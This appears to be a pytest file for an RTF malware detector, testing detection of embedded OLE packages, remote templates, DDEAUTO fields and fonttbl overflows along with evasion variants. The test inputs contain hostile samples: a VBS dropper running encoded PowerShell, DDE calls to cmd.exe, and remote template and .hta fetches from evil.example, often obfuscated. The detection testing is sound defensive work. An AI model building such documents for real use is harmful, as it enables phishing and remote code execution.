"""Spec 025 (DET-007c): RTF detection hardening, evasion, fuzz & anti-FP tests."""

from __future__ import annotations

import struct
from pathlib import Path

from malaz.analysis.clamav import ClamAVScanner
from malaz.analysis.windows_av import WindowsDefenderScanner
from malaz.core.dispatcher import Dispatcher
from malaz.core.rtf_extract import (
    _extract_package_stream,
    _parse_ole1_header,
    inspect_rtf_exploits,
    iter_rtf_objects,
)
from malaz.models import AnalysisContext, RiskLevel, _is_incomplete_rule
from malaz.pipelines.generic_pipeline import GenericPipeline


def _no_av_dispatcher() -> Dispatcher:
    return Dispatcher(
        av_scanner=WindowsDefenderScanner(enabled=False),
        clam_scanner=ClamAVScanner(enabled=False),
    )


def _ole1_embedded(class_name: bytes, native: bytes, topic: bytes = b"", item: bytes = b"") -> bytes:
    def _lstr(b: bytes) -> bytes:
        if not b:
            return struct.pack("<I", 0)
        z = b + b"\x00"
        return struct.pack("<I", len(z)) + z

    return (
        b"\x01\x05\x00\x00"
        + struct.pack("<I", 2)
        + _lstr(class_name)
        + _lstr(topic)
        + _lstr(item)
        + struct.pack("<I", len(native))
        + native
    )


def _ole1_linked(
    class_name: bytes,
    topic: bytes,
    item: bytes = b"",
    network_name: bytes = b"",
) -> bytes:
    def _lstr(b: bytes) -> bytes:
        if not b:
            return struct.pack("<I", 0)
        z = b + b"\x00"
        return struct.pack("<I", len(z)) + z

    return (
        b"\x01\x05\x00\x00"
        + struct.pack("<I", 1)
        + _lstr(class_name)
        + _lstr(topic)
        + _lstr(item)
        + _lstr(network_name)
    )


def _build_ole10_package(
    label: bytes,
    org_path: bytes,
    temp_path: bytes,
    data: bytes,
    *,
    flags2: int = 0x0000,
    org_type: int = 0x0003,
) -> bytes:
    buf = bytearray()
    buf += struct.pack("<H", 0x0002)
    buf += label + b"\x00"
    buf += org_path + b"\x00"
    buf += struct.pack("<HH", flags2, org_type)
    if org_type == 0x0003:
        tp = temp_path + b"\x00"
        buf += struct.pack("<I", len(tp)) + tp
        buf += struct.pack("<I", len(data)) + data
    return bytes(buf)


def test_rtf_objocx_activex_flagged(tmp_path: Path):
    """Spec 025: embedded \\objocx / \\objhtml ActiveX objects emit RTF_ACTIVE_OBJECT."""
    rtf = b"{\\rtf1\\ansi{\\object\\objocx{\\*\\objclass Word.Document.8}{\\*\\objdata 01050000}}}"
    f = inspect_rtf_exploits(rtf)
    assert f.activex_object is True

    # Also verify \objhtml
    rtf_html = b"{\\rtf1\\ansi{\\object\\objhtml{\\*\\objdata 01050000}}}"
    assert inspect_rtf_exploits(rtf_html).activex_object is True

    # Anti-FP: literal escaped \\objocx or \objocx without \object/\objdata must NOT fire.
    assert inspect_rtf_exploits(b"{\\rtf1\\ansi\\object Literal \\\\objocx text}").activex_object is False
    assert inspect_rtf_exploits(b"{\\rtf1\\ansi Standalone \\objocx without object}").activex_object is False

    p = tmp_path / "activex.rtf"
    p.write_bytes(rtf)
    res = _no_av_dispatcher().scan_path(p)
    ids = {i.rule_id for i in res.all_indicators()}
    assert "RTF_ACTIVE_OBJECT" in ids
    assert res.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)


def test_rtf_trailing_payload_and_polyglot(tmp_path: Path):
    """Spec 025: extra top-level groups and binary overlays after root '}' emit RTF_TRAILING_PAYLOAD."""
    # Case 1: Extra top-level RTF groups (>= 2 groups, >= 256 non-ws bytes)
    extra = b"{group_one_padding_1234567890_abcdef}" * 10
    rtf_extra = b"{\\rtf1\\ansi Hello world}" + extra
    assert inspect_rtf_exploits(rtf_extra).trailing_payload is True

    # Case 2: Fake RTF header polyglot with binary high-entropy overlay
    rtf_poly = b"{\\rtf1}" + bytes(range(128, 256)) * 4
    assert inspect_rtf_exploits(rtf_poly).trailing_payload is True

    # Case 3: Embedded ZIP magic hidden behind >4 KiB leading whitespace padding in tail
    rtf_pad_magic = b"{\\rtf1\\ansi hi}" + (b" " * 5000) + b"PK\x03\x04" + b"A" * 300
    assert inspect_rtf_exploits(rtf_pad_magic).trailing_payload is True

    p = tmp_path / "poly.rtf"
    p.write_bytes(rtf_extra)
    res = _no_av_dispatcher().scan_path(p)
    ids = {i.rule_id for i in res.all_indicators()}
    assert "RTF_TRAILING_PAYLOAD" in ids
    assert res.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)


def test_rtf_bin_skip_and_escaped_backslash_in_trailing_walk():
    """Spec 025: \\binN raw bytes with '}' must NOT close root early; \\\\bin100 { is literal text."""
    # Benign \pict\binN containing raw '}' bytes inside the binary image run:
    raw_bin = b"\x00\xff}}}}}}not_closing_root" + b"X" * 300
    benign_bin_rtf = (
        b"{\\rtf1\\ansi{\\pict\\bin"
        + str(len(raw_bin)).encode("ascii")
        + b" "
        + raw_bin
        + b"} trailing text inside root "
        + b"{sub1_long_group_padding}{sub2_long_group_padding}}"
    )
    f = inspect_rtf_exploits(benign_bin_rtf)
    assert f.trailing_payload is False
    assert f.inspect_truncated is False

    # Escaped backslash before bin100 (\\bin100 {) must NOT skip 100 bytes:
    escaped_bin_rtf = (
        b"{\\rtf1\\ansi Path C:\\\\bin100 {inner} end}"
        + b"{extra_one_padding_1234567890}" * 10
    )
    assert inspect_rtf_exploits(escaped_bin_rtf).trailing_payload is True

    # \bin0 is a valid no-op; negative \bin-10 must not loop infinitely:
    assert inspect_rtf_exploits(b"{\\rtf1\\ansi\\bin0\\bin-10 Hello}").trailing_payload is False

    # \bin999999999 overflow must trigger inspect_truncated (Completeness Invariant!):
    overflow_rtf = b"{\\rtf1\\ansi\\bin999999999 Hello}"
    f_ov = inspect_rtf_exploits(overflow_rtf)
    assert f_ov.inspect_truncated is True


def test_rtf_objdata_numeric_param_obfuscation():
    """Spec 025: \\objdata with numeric params (space/tab/CRLF/negative/11+ digits) unwraps cleanly."""
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1 = _ole1_embedded(b"Equation.3", ole_payload)
    hex_str = ole1.hex().encode("ascii")

    for prefix in (
        b"\\objdata123 ",
        b"\\objdata0\t",
        b"\\objdata-1\r\n",
        b"\\objdata00000000001 ",
    ):
        rtf = b"{\\rtf1\\object{\\*" + prefix + hex_str + b"}}"
        extracted = list(iter_rtf_objects(rtf))
        assert len(extracted) == 1, f"failed for prefix {prefix!r}"
        assert extracted[0][1] == ole_payload
        assert inspect_rtf_exploits(rtf).equation_editor is True


def test_rtf_remote_template_flagged():
    """Spec 025: Word {\\*\\template ...} with external URL/UNC/hex-escaped/nested group fires."""
    # Plain HTTPS + nested formatting group + case-insensitive
    rtf_http = b"{\\rtf1{\\*\\TEMPLATE {\\f0 }https://evil.example/a.dotm}}"
    assert inspect_rtf_exploits(rtf_http).remote_template is True

    # Hex-escaped UNC (\\'5c\\'5c must stay \\\\, never collapsed to single \\!)
    rtf_hex_unc = b"{\\rtf1{\\*\\template \\'5c\\'5cevil.example\\'5cshare\\'5ca.dotm}}"
    assert inspect_rtf_exploits(rtf_hex_unc).remote_template is True

    # Unicode \uN obfuscated https:// (h=104, t=116, t=116, p=112)
    rtf_uni = b"{\\rtf1{\\*\\template \\u104?\\u116?\\u116?\\u112?://evil.example/x.dotm}}"
    assert inspect_rtf_exploits(rtf_uni).remote_template is True

    # Anti-FP: local template path, Windows device path \\?\ / \\.\, or prose C:\\template\\
    local_t = b"{\\rtf1{\\*\\template C:\\\\Users\\\\Me\\\\Normal.dotm}}"
    dev_t = b"{\\rtf1{\\*\\template \\\\\\\\?\\\\C:\\\\Normal.dotm}}"
    prose_t = b"{\\rtf1 Body C:\\\\template\\\\doc see https://example.org}"
    assert inspect_rtf_exploits(local_t).remote_template is False
    assert inspect_rtf_exploits(dev_t).remote_template is False
    assert inspect_rtf_exploits(prose_t).remote_template is False


def test_rtf_package_script_extracted(tmp_path: Path):
    """Spec 025: MS-OLEDS Package with temp_path priority extracts script payloads (.vbs/.hta)."""
    vbs = b'CreateObject("WScript.Shell").Run "powershell -enc SQBFAFgA"'
    # Spoofed label "Invoice.pdf" while temp_path is "dropper.vbs" + non-zero flags2
    pkg_native = _build_ole10_package(
        b"Invoice.pdf",
        b"C:\\Users\\a\\Invoice.pdf",
        b"C:\\Temp\\dropper.vbs",
        vbs,
        flags2=0x1234,
        org_type=0x0003,
    )
    ole1 = _ole1_embedded(b"Package", pkg_native)
    rtf = b"{\\rtf1\\object{\\*\\objdata " + ole1.hex().encode("ascii") + b"}}"

    extracted = list(iter_rtf_objects(rtf))
    assert len(extracted) == 1
    name, payload, err = extracted[0]
    assert err is None
    assert name.endswith(".vbs"), f"expected .vbs from temp_path priority, got {name}"
    assert payload == vbs

    # Command-line package (org_type == 0x0001) flags linked_external -> RTF_ACTIVE_OBJECT
    cmd_pkg = _build_ole10_package(b"run", b"cmd.exe /c whoami", b"", b"", org_type=0x0001)
    cmd_hex = _ole1_embedded(b"Package", cmd_pkg).hex().encode("ascii")
    rtf_cmd = b"{\\rtf1\\object{\\*\\objdata " + cmd_hex + b"}}"
    assert inspect_rtf_exploits(rtf_cmd).linked_external is True

    # Malformed Package with huge data_len must yield explicit error (never silent drop!)
    bad_pkg = (
        struct.pack("<H", 0x0002)
        + b"a.vbs\x00a.vbs\x00"
        + struct.pack("<HH", 0, 3)
        + struct.pack("<I", 6)
        + b"a.vbs\x00"
        + struct.pack("<I", 0xFFFFFFFF)
        + b"short"
    )
    bad_hex = _ole1_embedded(b"Package", bad_pkg).hex().encode("ascii")
    rtf_bad = b"{\\rtf1\\object{\\*\\objdata " + bad_hex + b"}}"
    bad_out = list(iter_rtf_objects(rtf_bad))
    assert len(bad_out) == 1 and bad_out[0][2] is not None


def test_rtf_inspect_limit_completeness(tmp_path: Path):
    """Spec 025: Completeness Invariant - RTF_INSPECT_LIMIT is in _INCOMPLETE_RULES and >= YELLOW."""
    assert _is_incomplete_rule("RTF_INSPECT_LIMIT") is True

    rtf = b"{\\rtf1\\ansi\\bin999999999 Hello}"
    ctx = AnalysisContext(path=Path("big.rtf"), data=rtf, size=len(rtf), detected_type="rtf")
    inds = GenericPipeline().analyze(ctx)
    ids = {i.rule_id for i in inds}
    assert "RTF_INSPECT_LIMIT" in ids

    p = tmp_path / "ov.rtf"
    p.write_bytes(rtf)
    res = _no_av_dispatcher().scan_path(p)
    assert res.is_incomplete is True
    assert res.risk_level in (RiskLevel.YELLOW, RiskLevel.RED)


def test_rtf_linked_ole1_and_mscomctl_and_fonttbl():
    """Spec 025: Linked OLE1, CVE-2012-0158 CLSID/ProgID, and CVE-2023-21716 fonttbl."""
    # Linked OLE1 with long (>256B) URL in NetworkName (no truncation bypass!)
    long_url = b"\\\\evil.example\\share\\" + b"a" * 300 + b".hta"
    linked = _ole1_linked(b"OLE2Link", b"local", b"item", long_url)
    rtf_link = b"{\\rtf1\\object{\\*\\objdata " + linked.hex().encode("ascii") + b"}}"
    f_link = inspect_rtf_exploits(rtf_link)
    assert f_link.linked_external is True
    assert f_link.dangerous_ole_class is True

    # Versioned ProgID MSComctlLib.ListViewCtrl.2 + CVE-2012-0158 ListView CLSID
    clsid_lv = bytes.fromhex("4bf0d1bd8b85d111b16a00c0f0283628")
    lv_ole = _ole1_embedded(b"MSComctlLib.ListViewCtrl.2", clsid_lv + b"\x00" * 32)
    rtf_lv = b"{\\rtf1\\object{\\*\\objdata " + lv_ole.hex().encode("ascii") + b"}}"
    assert inspect_rtf_exploits(rtf_lv).dangerous_ole_class is True

    # CVE-2023-21716: decoy first \fonttbl + second malicious \fonttbl with 2100 entries (unbraced & prefixed)
    mal_ft = b"{\\fonttbl{\\f0 Arial;}}{\\fonttbl" + b"".join(
        f"\\flomajor\\f{i} A;".encode("ascii") for i in range(2100)
    ) + b"}"
    rtf_ft = b"{\\rtf1\\ansi" + mal_ft + b"Hello}"
    assert inspect_rtf_exploits(rtf_ft).fonttbl_overflow is True

    # Fuzz/bounds: huge negative/unsigned OLE1 lengths never crash or OOM
    for bad in (
        b"\x01\x05\x00\x00\x02\x00\x00\x00\xff\xff\xff\xff",
        b"\x01\x05\x00\x00\x01\x00\x00\x00\x04\x00\x00\x00abc\x00\xff\xff\xff\x7f",
    ):
        hdr = _parse_ole1_header(bad)
        assert hdr is None or hdr.malformed is True
    assert _extract_package_stream(b"\x02\x00no_nul_terminator")[:2] == (None, None)


def test_rtf_fldinst_hardening_and_anti_fp():
    """Spec 025: \\fldinst catches DDEAUTO/DDE+exec/hex-obf INCLUDEPICTURE but NEVER FPs on HYPERLINK."""
    # Malicious: hex-escaped INCLUDEPICTURE + external URL
    rtf_inc = b"{\\rtf1{\\field{\\*\\fldinst \\'49NCLUDEPICTURE \"https://evil.example/x.png\"}}}"
    assert inspect_rtf_exploits(rtf_inc).external_field is True

    # Malicious: Unicode-escaped DDEAUTO
    rtf_dde = b"{\\rtf1{\\field{\\*\\fldinst \\u68?\\u68?EAUTO c:\\\\windows\\\\system32\\\\cmd.exe}}}"
    assert inspect_rtf_exploits(rtf_dde).external_field is True

    # Malicious: DDE with PowerShell target
    rtf_dde2 = b"{\\rtf1{\\field{\\*\\fldinst DDE powershell \"-c calc\"}}}"
    assert inspect_rtf_exploits(rtf_dde2).external_field is True

    # CRITICAL Anti-FP: benign Word HYPERLINK must NEVER match 'link' inside HYPERLINK!
    rtf_hl = b'{\\rtf1{\\field{\\*\\fldinst HYPERLINK "https://www.example.org/docs"}{\\fldrslt Click}}}'
    assert inspect_rtf_exploits(rtf_hl).external_field is False

    # Anti-FP: benign prose with "DDE" in a TOC/XE field
    rtf_xe = b'{\\rtf1{\\field{\\*\\fldinst XE "DDE Beispieltext"}}}'
    assert inspect_rtf_exploits(rtf_xe).external_field is False


def test_rtf_benign_real_world_patterns_zero_fp():
    """Spec 025: real Word/WordPad/LibreOffice patterns stay 100% clean (0 FP)."""
    # 1. Word RTF with \datastore + \themedata + \rtlch + trailing NUL/CRLF padding
    word_rtf = (
        b"{\\rtf1\\ansi{\\fonttbl{\\f0 Calibri;}}"
        b"{\\*\\themedata 504b030400000000}"
        b"{\\*\\datastore 0105000002000000180000004d73786d6c3200000000000000000000}"
        b"{\\rtlch Hello} Normal text.}\r\n\x00\x00\x00\x00" * 1
    )
    # 2. Multi-page Word RTF with >2,500 body font runs {\f1 text} (outside \fonttbl!)
    body_runs = b"{\\rtf1\\ansi{\\fonttbl{\\f0 Arial;}{\\f1 Times;}}" + b"{\\f1 word }" * 2500 + b"}"
    # 3. Legacy Word-2003 single trailing group after '}'
    legacy_rtf = b"{\\rtf1\\ansi Hello world}{\\*\\generator Msftedit 5.41.15.1507; " + b"x" * 300 + b"}"
    # 4. Short UTF-8 trailing comment (<256 bytes)
    short_tail = b"{\\rtf1\\ansi Hello}" + "Kommentar mit Umlauten äöü".encode()

    for sample in (word_rtf, body_runs, legacy_rtf, short_tail):
        f = inspect_rtf_exploits(sample)
        assert not f.obfuscated_header
        assert not f.equation_editor
        assert not f.auto_object
        assert not f.activex_object
        assert not f.external_field
        assert not f.remote_template
        assert not f.linked_external
        assert not f.dangerous_ole_class
        assert not f.fonttbl_overflow
        assert not f.trailing_payload
        assert not f.inspect_truncated


def test_rtf_review_r1_nul_truncation_ignorable_groups_and_overflow_guards():
    """Goldfish review r1 regressions: NUL-byte truncation, {\\*\\...} in snippets, tail/fldinst caps."""
    # Major 1a: NUL-padded OLE1 class_name ("Package\x00x" and "OLE2Link\x00x") must truncate at first NUL
    vbs = b'CreateObject("WScript.Shell").Run "calc"'
    # Major 1b: temp_path "dropper.vbs\x00.pdf" must resolve to .vbs, not .pdf
    pkg_native = _build_ole10_package(
        b"Invoice.pdf",
        b"C:\\a\\Invoice.pdf",
        b"C:\\Temp\\dropper.vbs\x00.pdf",
        vbs,
    )
    ole1_nul_pkg = _ole1_embedded(b"Package\x00x", pkg_native)
    rtf_pkg = b"{\\rtf1\\object{\\*\\objdata " + ole1_nul_pkg.hex().encode("ascii") + b"}}"
    extracted = list(iter_rtf_objects(rtf_pkg))
    assert len(extracted) == 1
    assert extracted[0][0].endswith(".vbs")
    assert extracted[0][1] == vbs

    ole1_nul_link = _ole1_linked(b"OLE2Link\x00junk", b"https://evil.example/a.hta")
    rtf_link = b"{\\rtf1\\object{\\*\\objdata " + ole1_nul_link.hex().encode("ascii") + b"}}"
    f_link = inspect_rtf_exploits(rtf_link)
    assert f_link.dangerous_ole_class is True
    assert f_link.linked_external is True

    # Major 2a: Tail \bin999999999 overflow must NOT silently suppress trailing payload -> inspect_truncated
    rtf_tail_ov = b"{\\rtf1\\ansi hi}\\bin999999999 " + b"{extra_group_payload_123456}" * 12
    assert inspect_rtf_exploits(rtf_tail_ov).inspect_truncated is True

    # Major 2b: \fldinst >1024 B padding before DDEAUTO/INCLUDEPICTURE -> inspect_truncated
    rtf_fld_pad1 = b"{\\rtf1{\\field{\\*\\fldinst " + (b" " * 1100) + b"DDEAUTO cmd.exe}}}"
    rtf_fld_pad2 = (
        b"{\\rtf1{\\field{\\*\\fldinst INCLUDEPICTURE "
        + (b" " * 1100)
        + b'"https://evil.example/x.png"}}}'
    )
    assert inspect_rtf_exploits(rtf_fld_pad1).inspect_truncated is True
    assert inspect_rtf_exploits(rtf_fld_pad2).inspect_truncated is True
    # Benign long HYPERLINK (>1024 B) must NOT false-positive as inspect_truncated or external_field
    rtf_long_hl = (
        b'{\\rtf1{\\field{\\*\\fldinst HYPERLINK "https://example.org/'
        + (b"a" * 1100)
        + b'"}}}'
    )
    f_hl = inspect_rtf_exploits(rtf_long_hl)
    assert f_hl.external_field is False
    assert f_hl.inspect_truncated is False

    # Major 3: {\*\...} ignorable groups inside \fldinst and \template must be skipped cleanly
    rtf_ign_dde = b"{\\rtf1{\\field{\\*\\fldinst {\\*\\a x}DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe}}}"
    rtf_ign_inc = b'{\\rtf1{\\field{\\*\\fldinst {\\*\\a x}INCLUDEPICTURE "https://evil.example/x.png"}}}'
    rtf_ign_tpl = b"{\\rtf1{\\*\\template ht{\\*\\a x}tps://evil.example/a.dotm}}"
    assert inspect_rtf_exploits(rtf_ign_dde).external_field is True
    assert inspect_rtf_exploits(rtf_ign_inc).external_field is True
    assert inspect_rtf_exploits(rtf_ign_tpl).remote_template is True

    # Nit 2: negative numparam directly before '{' without whitespace (\objdata-1{\*\x}...)
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1_eq = _ole1_embedded(b"Equation.3", ole_payload).hex().encode("ascii")
    rtf_neg = b"{\\rtf1\\object{\\*\\objdata-1{\\*\\junk 1234}" + ole1_eq + b"}}"
    assert len(list(iter_rtf_objects(rtf_neg))) == 1
    assert inspect_rtf_exploits(rtf_neg).equation_editor is True


def test_rtf_review_r2_nested_fldinst_crlf_uc0_and_positive_numparam():
    """Goldfish review r2 regressions: nested \\fldinst, raw CR/LF, \\uc0, DDE ws, positive numparam."""
    # MAJOR-1: nested \fldinst inside QUOTE / bare nested field must NOT be skipped
    nested_dde = (
        b"{\\rtf1{\\field{\\*\\fldinst QUOTE "
        b"{\\field{\\*\\fldinst DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe}}}}}"
    )
    nested_inc = (
        b"{\\rtf1{\\field{\\*\\fldinst "
        b'{\\field{\\*\\fldinst INCLUDEPICTURE "https://evil.example/x.png"}}}}}'
    )
    assert inspect_rtf_exploits(nested_dde).external_field is True
    assert inspect_rtf_exploits(nested_inc).external_field is True

    # MAJOR-2: raw unescaped CR/LF splits inside \template and \fldinst are ignored per MS-RTF
    crlf_tpl = b"{\\rtf1{\\*\\template ht\r\ntps://evil.example/a.dotm}}"
    crlf_dde = b"{\\rtf1{\\field{\\*\\fldinst DD\r\nEAUTO cmd.exe}}}"
    crlf_inc = b'{\\rtf1{\\field{\\*\\fldinst INCLUDE\r\nPICTURE "https://evil.example/x.png"}}}'
    assert inspect_rtf_exploits(crlf_tpl).remote_template is True
    assert inspect_rtf_exploits(crlf_dde).external_field is True
    assert inspect_rtf_exploits(crlf_inc).external_field is True

    # MAJOR-3: positive \objdata numparam directly before '{' or '\' without breaking no-space 01050000
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1_eq = _ole1_embedded(b"Equation.3", ole_payload).hex().encode("ascii")
    for prefix in (b"\\objdata123{\\*\\junk 1234}", b"\\objdata123\\f0 "):
        rtf_pos = b"{\\rtf1\\object{\\*" + prefix + ole1_eq + b"}}"
        assert len(list(iter_rtf_objects(rtf_pos))) == 1, f"failed for {prefix!r}"
        assert inspect_rtf_exploits(rtf_pos).equation_editor is True

    # NIT-1: \uc0 unicode escapes (0 replacement chars after \uN)
    uc0_tpl = b"{\\rtf1{\\*\\template \\uc0\\u104\\u116\\u116\\u112://evil.example/a.dotm}}"
    uc0_dde = b"{\\rtf1{\\field{\\*\\fldinst \\uc0\\u68\\u68EAUTO cmd.exe}}}"
    assert inspect_rtf_exploits(uc0_tpl).remote_template is True
    assert inspect_rtf_exploits(uc0_dde).external_field is True

    # NIT-2: whitespace padding (>64 spaces) between DDE and cmd.exe
    ws_dde = b"{\\rtf1{\\field{\\*\\fldinst DDE " + (b" " * 80) + b"cmd.exe}}}"
    assert inspect_rtf_exploits(ws_dde).external_field is True


def test_rtf_review_r3_split_fldinst_keyword_truncation():
    """Goldfish review r3 regression: keyword split across 1024 B cap triggers inspect_truncated."""
    pad = b"{\\*\\a " + (b"x" * 1100) + b"}"
    split_dde = b"{\\rtf1{\\field{\\*\\fldinst DD" + pad + b"EAUTO cmd.exe}}}"
    split_inc = b"{\\rtf1{\\field{\\*\\fldinst INCLUDE" + pad + b'PICTURE "https://evil.example/x.png"}}}'
    assert inspect_rtf_exploits(split_dde).inspect_truncated is True
    assert inspect_rtf_exploits(split_inc).inspect_truncated is True

    # Long benign HYPERLINK (>1024 B) has whitespace after HYPERLINK -> stays clean (0 FP)
    long_hl = b'{\\rtf1{\\field{\\*\\fldinst HYPERLINK "https://example.org/' + (b"a" * 1200) + b'"}}}'
    f_hl = inspect_rtf_exploits(long_hl)
    assert f_hl.external_field is False
    assert f_hl.inspect_truncated is False


def test_rtf_review_r4_leading_zeros_and_crlf_before_u_replacement():
    """Goldfish review r4 regressions: leading-zero \\uN/\\ucN/\\binN and CR/LF before \\uN replacement."""
    # Major 1: leading zeros in \uN and \ucN must not trigger length-cap bypass
    lz_tpl = (
        b"{\\rtf1{\\*\\template "
        b"\\u000000104?\\u000000116?\\u000000116?\\u000000112?://evil.example/a.dotm}}"
    )
    lz_uc = b"{\\rtf1{\\field{\\*\\fldinst \\uc00000\\u68\\u68EAUTO cmd.exe}}}"
    assert inspect_rtf_exploits(lz_tpl).remote_template is True
    assert inspect_rtf_exploits(lz_uc).external_field is True

    # Sister spot: leading-zero benign \bin000000000005 must NOT falsely flag inspect_truncated
    lz_bin = b"{\\rtf1\\ansi{\\pict\\bin000000000005 12345}Hello}"
    f_bin = inspect_rtf_exploits(lz_bin)
    assert f_bin.inspect_truncated is False
    assert f_bin.trailing_payload is False

    # Major 2: raw CR/LF between \uN and its ANSI replacement '?' must be ignored per MS-RTF
    crlf_u_fld = b"{\\rtf1{\\field{\\*\\fldinst \\u68 \r\n?\\u68 \r\n?EAUTO cmd.exe}}}"
    crlf_u_tpl = (
        b"{\\rtf1{\\*\\template "
        b"\\u104 \r\n?\\u116 \r\n?\\u116 \r\n?\\u112 \r\n?://evil.example/a.dotm}}"
    )
    assert inspect_rtf_exploits(crlf_u_fld).external_field is True
    assert inspect_rtf_exploits(crlf_u_tpl).remote_template is True


def test_rtf_review_r5_fldinst_numparam_escaped_u_repl_and_long_objdata_numparam():
    """Goldfish review r5: \\fldinst/\\template numparams, escaped \\uN repl, 11-digit \\objdata."""
    # MAJOR-1: optional numeric params on \fldinst and \template
    fi0 = b"{\\rtf1{\\field{\\*\\fldinst0 DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe}}}"
    fi_neg = b'{\\rtf1{\\field{\\*\\fldinst-1 INCLUDEPICTURE "https://evil.example/x.png"}}}'
    fi_pos = b'{\\rtf1{\\field{\\*\\fldinst123 DDE powershell "-c calc"}}}'
    tpl0 = b"{\\rtf1{\\*\\template0 https://evil.example/a.dotm}}"
    assert inspect_rtf_exploits(fi0).external_field is True
    assert inspect_rtf_exploits(fi_neg).external_field is True
    assert inspect_rtf_exploits(fi_pos).external_field is True
    assert inspect_rtf_exploits(tpl0).remote_template is True

    # MAJOR-2: escaped 2-byte ANSI replacement chars (\\, \{, etc.) after \uN
    esc_fld = b"{\\rtf1{\\field{\\*\\fldinst \\u68\\\\\\u68\\\\EAUTO cmd.exe}}}"
    esc_tpl = b"{\\rtf1{\\*\\template \\u104\\{\\u116\\{\\u116\\{\\u112\\{://evil.example/a.dotm}}"
    assert inspect_rtf_exploits(esc_fld).external_field is True
    assert inspect_rtf_exploits(esc_tpl).remote_template is True

    # MAJOR-3: 8+/11-digit positive \objdata numparam directly before '{' or '\'
    ole_payload = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64
    ole1_eq = _ole1_embedded(b"Equation.3", ole_payload).hex().encode("ascii")
    for prefix in (b"\\objdata00000000001{\\*\\junk 1234}", b"\\objdata123456789\\f0 "):
        rtf = b"{\\rtf1\\object{\\*" + prefix + ole1_eq + b"}}"
        assert len(list(iter_rtf_objects(rtf))) == 1, f"failed for {prefix!r}"
        assert inspect_rtf_exploits(rtf).equation_editor is True
